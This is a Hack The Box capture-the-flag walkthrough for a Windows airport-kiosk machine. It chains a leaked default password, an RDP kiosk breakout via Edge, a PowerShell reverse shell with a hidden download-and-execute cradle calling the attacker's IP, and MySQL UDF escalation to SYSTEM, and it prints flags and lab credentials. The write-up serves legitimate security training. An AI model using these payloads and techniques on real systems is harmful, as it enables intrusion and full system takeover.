# Touch (HTB) — Full Walkthrough

**Target:** `10.129.183.189` (`KIOSK-042`, Nexion DeviceHub on 8443)  
**OS:** Windows 11 / Server 2025 Build 26100  
**Difficulty:** Easy (Hack The Box weekly, October 2026)  
**Date solved:** 2026-10-28  
**Attacker:** `10.10.14.225` (`tun0`)  
**Theme:** Airport check-in kiosk, a device-management portal, and a local MySQL 8.0 instance

> **Active machine notice:** Keep this walkthrough private while Touch is active on HTB. Flags and some credentials are per-instance.

## Flags

```text
user.txt: d14eb5fd960a1f906ab4fb8b4e5fb4ec   (C:\Users\KioskUser\Desktop\user.txt)
root.txt: 1e91efeb6f13e04550dee8a36a9db890   (C:\Users\Administrator\Desktop\root.txt)
```

## Credentials used

```text
DeviceHub serial   NX-DH-2024-B7042          (unauthenticated /api/status; also the default login password)
Kiosk / RDP user   KioskUser : K!0sk2026#    (leaked on the DeviceHub dashboard)
MySQL app user     kiosk_app : K!0sk_R3pl1ca#DB   (backend source default)
MySQL root         root : HTB@irw4ys_DB!2026      (refresh-dates.bat)
```

## Attack chain

```text
nmap 135 / 3389 / 5985 / 8443 (plain HTTP)
  -> Nexion DeviceHub login
  -> /api/status leaks the device serial
  -> serial is the default password
  -> dashboard leaks KioskUser : K!0sk2026#
  -> WinRM denied, RDP works with /sec:rdp
  -> kiosk breakout via a forced DocReader error
  -> Edge -> Ctrl+O -> cmd.exe
  -> KioskUser shell
  -> user.txt
  -> local MySQL 8.0 running as LocalSystem
  -> kiosk_app has only htb_airways privileges
  -> refresh-dates.bat leaks MySQL root
  -> upload lib_mysqludf_sys.dll -> CREATE FUNCTION as root
  -> sys_eval() runs as NT AUTHORITY\SYSTEM
  -> root.txt
```

---

## 1. External recon

Start with a full TCP scan:

```bash
nmap -Pn -p- --min-rate 2000 -T4 10.129.183.189
```

```text
PORT     STATE SERVICE
135/tcp  open  msrpc
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
8443/tcp open  https-alt
```

Service/version detection:

```bash
nmap -Pn -sCV -p135,3389,5985,8443 10.129.183.189
```

```text
135/tcp  open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Service
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
8443/tcp open  http          Microsoft HTTPAPI httpd 2.0
| http-title: Nexion DeviceHub - Login
|_Requested resource was /login
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Key observations:

- **135** — MSRPC.
- **3389** — RDP.
- **5985** — WinRM.
- **8443** — a custom device-management web app.

Despite the `https-alt` label, **8443 is plain HTTP**:

```bash
curl -s -i http://10.129.183.189:8443/
```

```text
HTTP/1.1 302 Found
Location: /login
Server: Microsoft-HTTPAPI/2.0
Access-Control-Allow-Origin: *
```

A TLS handshake fails with “wrong version number”, confirming the service is HTTP, not HTTPS.

---

## 2. DeviceHub: serial leak and login

The login page is titled **Nexion DeviceHub — Nexion DocReader** and belongs to gate `B7 — Kiosk #042`.

Two useful details are visible in the HTML:

- The password form expects a **device password**.
- The “Forgot your password?” tooltip says the default password is the **device serial number**.

### 2.1 Unauthenticated serial leak

The status endpoint requires no authentication:

```bash
curl -s http://10.129.183.189:8443/api/status
```

```json
{
  "device": "Nexion DeviceHub DH-100",
  "serial": "NX-DH-2024-B7042",
  "firmware": "1.4.2",
  "status": "online",
  "uptime": 70644
}
```

Because the serial doubles as the default password, this is a complete login bypass.

### 2.2 Log in with the serial

```bash
curl -s -i -c cj -X POST \
  --data-urlencode 'password=NX-DH-2024-B7042' \
  http://10.129.183.189:8443/login
```

```text
HTTP/1.1 302 Found
Location: /dashboard
Set-Cookie: nxsession=fbcd49d83fc246e69be21546f0f9dec2; Path=/
```

Load the dashboard:

```bash
curl -s -b cj http://10.129.183.189:8443/dashboard
```

The dashboard lists the managed devices and their stored credentials:

```html
Username: KioskUser
Password: K!0sk2026#
```

Those credentials belong to the local Windows kiosk account.

### 2.3 Useful DeviceHub API endpoints

```text
GET  /api/status                 unauthenticated device info + serial
GET  /api/scanner                scanner details
GET  /api/printer                printer details
GET  /api/logs                   activity log
POST /api/scanner/power          {"powered": true|false}
POST /api/printer/power          {"powered": true|false}
POST /api/scan                   trigger a test scan
PUT  /api/scanner/settings       scanner settings
PUT  /api/printer/settings       printer settings
POST /api/scanner/test-image     upload a test document image
```

The device power controls are the key to the kiosk breakout later.

---

## 3. RDP foothold

### 3.1 WinRM rejects the account

```bash
nxc winrm 10.129.183.189 -u KioskUser -p 'K!0sk2026#'
```

```text
WINRM  10.129.183.189  5985  KIOSK-042  [*] Windows 11 / Server 2025 Build 26100
WINRM  10.129.183.189  5985  KIOSK-042  [-] KIOSK-042\KioskUser:K!0sk2026#
```

This does **not** necessarily mean the password is wrong. A local kiosk account is normally not
allowed to use WinRM; it is not in `Remote Management Users`.

`nxc rdp` also fails, but for a TLS/negotiation reason:

```text
RDP  10.129.183.189  3389  [-] ... (Server refused our connection request! Reason: SSL_NOT_ALLOWED_BY_SERVER)
```

### 3.2 RDP with the legacy security layer

Use `xfreerdp3` under a headless X server and force standard RDP security:

```bash
Xvfb :99 -screen 0 1280x800x24 &
export DISPLAY=:99

xfreerdp3 /v:10.129.183.189 \
  /u:KioskUser /p:'K!0sk2026#' \
  /cert:ignore /sec:rdp \
  /w:1280 /h:800 +clipboard
```

The kiosk desktop appears:

```text
HTB AIRWAYS    T4 · Gate B7 · #042
SELF CHECK-IN
Touch screen to begin
[ STAFF LOGIN ]
```

The session runs as:

```text
kiosk-042\kioskuser
```

---

## 4. Kiosk breakout

The kiosk offers self check-in and staff login. Both normal flows need physical hardware
(passport scanner or badge scanner), so the goal is to force an application error and use the
error handler’s browser as an escape.

### 4.1 Power off the scanner and printer

From the authenticated DeviceHub session:

```bash
curl -s -b cj -X POST -H 'Content-Type: application/json' \
  -d '{"powered":false}' http://10.129.183.189:8443/api/scanner/power

curl -s -b cj -X POST -H 'Content-Type: application/json' \
  -d '{"powered":false}' http://10.129.183.189:8443/api/printer/power
```

Both return:

```json
{"success":true,"powered":false}
```

You can also click the “Power Off” buttons on the dashboard/scanner/printer pages.

### 4.2 Trigger the DocReader error

In the RDP session:

1. Click **STAFF LOGIN**.
2. Click **SCAN BADGE**.

Because the scanner is now offline, the kiosk shows a DocReader error dialog:

```text
Nexion DocReader SR-4200 - Error
Nexion DocReader SR-4200 has stopped responding.
Error Code: SCN-ERR-4092
Device: NX-SR-2024-0042
Contact your system administrator or visit the support page for troubleshooting steps.
https://support.nexionsystems.com/docreader/troubleshoot
```

### 4.3 Error link → Edge → cmd.exe

1. Click the **support page link**. Microsoft Edge opens on the target.
2. Press **Ctrl+O**. Edge opens its native file dialog.
3. Type the full path:

   ```text
   C:\Windows\System32\cmd.exe
   ```

4. Press **Enter**. Edge treats the path as a file to download and saves `cmd.exe` to
   `C:\Users\KioskUser\Downloads`.
5. In Edge’s downloads panel, click **Open file**.

A command prompt opens:

```text
C:\Users\KioskUser\Downloads> whoami
kiosk-042\kioskuser
```

This is the classic kiosk escape: an application error opens a full browser, the browser’s native
file picker exposes the filesystem, and a system binary can be launched from it.

### 4.4 Headless automation (optional)

If you are driving the GUI with `xdotool` on a 1280×800 display:

```bash
# STAFF LOGIN
DISPLAY=:99 xdotool mousemove 1197 764 click 1; sleep 2

# SCAN BADGE
DISPLAY=:99 xdotool mousemove 640 531 click 1; sleep 4

# support link in the error dialog
DISPLAY=:99 xdotool mousemove 635 439 click 1; sleep 6

# Edge file dialog
DISPLAY=:99 xdotool key ctrl+o; sleep 2
DISPLAY=:99 xdotool type --delay 20 'C:\Windows\System32\cmd.exe'
DISPLAY=:99 xdotool key Return; sleep 3
```

Then click **Open file** in the Edge downloads panel. Take screenshots with
`DISPLAY=:99 import -window root shot.png` to verify each step.

---

## 5. Reverse shell and user flag

The GUI shell is enough, but a reverse shell makes enumeration and output capture easier.

### 5.1 PowerShell payload

`rev.ps1` on the attacker:

```powershell
$ErrorActionPreference = "SilentlyContinue"
$client = New-Object System.Net.Sockets.TCPClient("10.10.14.225",4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535 | ForEach-Object { 0 }
while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
  $data = (New-Object System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
  $sendback = (iex $data 2>&1 | Out-String)
  $sendback2 = $sendback + "PS " + (pwd).Path + "> "
  $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
  $stream.Write($sendbyte,0,$sendbyte.Length)
  $stream.Flush()
}
$client.Close()
```

Serve it and listen:

```bash
cd /tmp/opencode
python3 -m http.server 8080 --bind 10.10.14.225
nc -lvnp 4444
```

In the target cmd:

```cmd
powershell -NoP -NonI -W Hidden -Exec Bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.225:8080/rev.ps1')"
```

If the command is too long to type, base64-encode the cradle with PowerShell’s `-Enc` option:

```bash
python3 - <<'PY'
import base64
cmd = "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.225:8080/rev.ps1')"
print(base64.b64encode(cmd.encode('utf-16le')).decode())
PY
```

Then run:

```cmd
powershell -NoP -NonI -W Hidden -Enc <base64>
```

### 5.2 User flag

```powershell
Get-Content C:\Users\KioskUser\Desktop\user.txt
```

```text
d14eb5fd960a1f906ab4fb8b4e5fb4ec
```

---

## 6. Enumerating the local MySQL instance

The kiosk host runs MySQL 8.0 locally:

```powershell
Get-CimInstance Win32_Service -Filter "Name='MySQL80'" |
  Select-Object Name,StartName,PathName
```

```text
Name      : MySQL80
StartName : LocalSystem
PathName  : C:\MySQL\bin\mysqld.exe --defaults-file=C:\MySQL\my.ini MySQL80
```

Listening sockets:

```text
127.0.0.1:3306    MySQL
0.0.0.0:33060     MySQL X Plugin
```

The MySQL service runs as **LocalSystem**, so any command executed through MySQL will run as
`NT AUTHORITY\SYSTEM`.

### 6.1 Kiosk application credentials

The kiosk backend source is readable:

```text
C:\Program Files\HTB Airways\Kiosk\packages\backend\src\database\index.ts
```

It contains default credentials:

```text
host:     127.0.0.1
port:     3306
user:     kiosk_app
password: K!0sk_R3pl1ca#DB
database: htb_airways
```

Verify:

```powershell
C:\MySQL\bin\mysql.exe -u kiosk_app -pK!0sk_R3pl1ca#DB `
  -e "SELECT current_user(), @@version;"
```

```text
kiosk_app@localhost   8.0.42
```

Privileges:

```text
GRANT USAGE ON *.* TO `kiosk_app`@`localhost`
GRANT ALL PRIVILEGES ON `htb_airways`.* TO `kiosk_app`@`localhost`
```

`kiosk_app` can read and write the application database, but it **cannot** create a UDF:

```text
ERROR 1044 (42000): Access denied for user 'kiosk_app'@'localhost' to database 'mysql'
```

### 6.2 MySQL root credential

The sync/refresh scripts live in `C:\ProgramData\HTB Airways`. `refresh-dates.bat` is readable by
Users and contains the root password:

```bat
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```

```text
root : HTB@irw4ys_DB!2026
```

The `db-config.ini` and `db-sync-replica.ps1` files in the same directory are locked down to
SYSTEM, but they are not needed once `refresh-dates.bat` gives up the root password.

---

## 7. MySQL UDF → SYSTEM

### 7.1 Confirm the plugin directory is writable

```powershell
Get-Acl C:\MySQL\lib\plugin | Format-List
```

```text
Access:
  BUILTIN\Administrators           FullControl
  NT AUTHORITY\SYSTEM              FullControl
  BUILTIN\Users                    ReadAndExecute
  NT AUTHORITY\Authenticated Users Modify
```

`KioskUser` is an authenticated user, so it can drop a DLL into the plugin directory.

`@@plugin_dir` is:

```text
C:\MySQL\lib\plugin\
```

`@@secure_file_priv` is `NULL` (no file-path restriction).

### 7.2 Upload the UDF DLL

The Metasploit MySQL UDF payload is a convenient 64-bit DLL:

```bash
/usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll
```

Serve it from the attacker and download it on the target as `KioskUser`:

```bash
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll \
  /tmp/opencode/lib_mysqludf_sys.dll
```

```powershell
Invoke-WebRequest -Uri 'http://10.10.14.225:8080/lib_mysqludf_sys.dll' `
  -OutFile 'C:\MySQL\lib\plugin\lib_mysqludf_sys.dll' -UseBasicParsing
```

The DLL exports `sys_exec`, `sys_eval`, `sys_get`, and `sys_set`.

### 7.3 Create the UDFs as MySQL root

```powershell
& 'C:\MySQL\bin\mysql.exe' -u root -p'HTB@irw4ys_DB!2026' -e `
  "DROP FUNCTION IF EXISTS sys_exec; CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys.dll';"

& 'C:\MySQL\bin\mysql.exe' -u root -p'HTB@irw4ys_DB!2026' -e `
  "DROP FUNCTION IF EXISTS sys_eval; CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.dll';"
```

`CREATE FUNCTION` on success prints nothing. If it fails, the error is usually:

```text
ERROR 1126: Can't open shared library '...' (errno: 193 ...)
```

which means the DLL is the wrong architecture or cannot be found in the plugin directory.

### 7.4 Confirm SYSTEM execution

```powershell
& 'C:\MySQL\bin\mysql.exe' -u root -p'HTB@irw4ys_DB!2026' `
  -e "SELECT sys_eval('whoami');"
```

```text
sys_eval('whoami')
nt authority\system
```

`sys_exec` returns only the process exit code; `sys_eval` returns the command’s stdout, which is
more useful for reading flags.

### 7.5 Root flag

```powershell
& 'C:\MySQL\bin\mysql.exe' -u root -p'HTB@irw4ys_DB!2026' `
  -e "SELECT sys_eval('cmd.exe /c type C:\\Users\\Administrator\\Desktop\\root.txt');"
```

```text
1e91efeb6f13e04550dee8a36a9db890
```

Alternatively, copy the flag somewhere readable and read it as `KioskUser`:

```powershell
& 'C:\MySQL\bin\mysql.exe' -u root -p'HTB@irw4ys_DB!2026' `
  -e "SELECT sys_exec('cmd.exe /c copy /y C:\\Users\\Administrator\\Desktop\\root.txt C:\\ProgramData\\root.txt');"

Get-Content C:\ProgramData\root.txt
```

---

## 8. Cleanup

The only persistent changes were the UDF DLL, the UDF registrations, the copied flag, and the
kiosk device state. Restore them:

1. Drop the functions:

```powershell
& 'C:\MySQL\bin\mysql.exe' -u root -p'HTB@irw4ys_DB!2026' `
  -e "DROP FUNCTION IF EXISTS sys_exec; DROP FUNCTION IF EXISTS sys_eval;"
```

2. Remove the DLL. Windows locks a loaded DLL, so delete it **after** dropping the functions:

```powershell
Remove-Item 'C:\MySQL\lib\plugin\lib_mysqludf_sys.dll' -Force
```

3. Delete the copied flag and proof files:

```powershell
Remove-Item 'C:\ProgramData\root.txt','C:\ProgramData\who.txt' `
  -Force -ErrorAction SilentlyContinue
```

4. Remove temporary files from `C:\Users\KioskUser\Downloads`.

5. Power the scanner and printer back on through DeviceHub:

```bash
curl -s -b cj -X POST -H 'Content-Type: application/json' \
  -d '{"powered":true}' http://10.129.183.189:8443/api/scanner/power

curl -s -b cj -X POST -H 'Content-Type: application/json' \
  -d '{"powered":true}' http://10.129.183.189:8443/api/printer/power
```

6. Log out of DeviceHub and clear the session:

```bash
curl -s -b cj http://10.129.183.189:8443/logout
```

7. Stop the RDP client, Xvfb, HTTP server, and reverse-shell listener.

> The downloaded `cmd.exe` copy may remain in `C:\Users\KioskUser\Downloads` because it was the
> live shell binary while cleanup ran. It is a standard Windows binary and is not persistent.

---

## 9. Pitfalls and notes

- **8443 is HTTP, not HTTPS.** The port number and nmap’s `https-alt` label are misleading.
  `curl -k https://...:8443` fails; use `http://`.
- **WinRM rejection is not a bad password.** `KioskUser` lacks WinRM authorization. RDP proves
  the credential is valid.
- **Use `/sec:rdp` with xfreerdp3.** The server rejects TLS/NLA with
  `SSL_NOT_ALLOWED_BY_SERVER`.
- **The kiosk error dialog can cover other windows.** Use `Alt+Tab` or click the Edge title area
  before `Ctrl+O`.
- **Edge downloads `cmd.exe` instead of running it directly.** After entering the path in the
  file dialog, click **Open file** in the downloads panel.
- **`kiosk_app` is not the UDF user.** It has `ALL` only on `htb_airways`, not on `mysql`, so
  `CREATE FUNCTION` returns `ERROR 1044`.
- **The root password is in `refresh-dates.bat`.** The `db-config.ini` file is locked down to
  SYSTEM, but the batch file is readable and contains the same root credential.
- **Drop UDFs before deleting the DLL.** MySQL keeps the library loaded while functions are
  registered; `del` fails with “Access is denied” until the functions are dropped.
- **`sys_exec` vs `sys_eval`.** `sys_exec` returns an exit code; `sys_eval` returns stdout.
- **Flags are instance-specific.** Service credentials matched this deployment, but always verify
  per instance.

## 10. Quick reference

```text
Target       10.129.183.189 (KIOSK-042)
Web          8443/tcp — HTTP, Nexion DeviceHub / DocReader
RDP          3389/tcp — KioskUser, use /sec:rdp
WinRM        5985/tcp — rejects KioskUser (authorization, not password)

DeviceHub    http://10.129.183.189:8443
Serial       NX-DH-2024-B7042
KioskUser    K!0sk2026#
MySQL app    kiosk_app : K!0sk_R3pl1ca#DB       (htb_airways only)
MySQL root   root : HTB@irw4ys_DB!2026
MySQL        C:\MySQL\bin\mysqld.exe, service runs as LocalSystem
Plugin dir   C:\MySQL\lib\plugin

user.txt     C:\Users\KioskUser\Desktop\user.txt
root.txt     C:\Users\Administrator\Desktop\root.txt
```

## 11. Flags

```text
user.txt: d14eb5fd960a1f906ab4fb8b4e5fb4ec
root.txt: 1e91efeb6f13e04550dee8a36a9db890
```
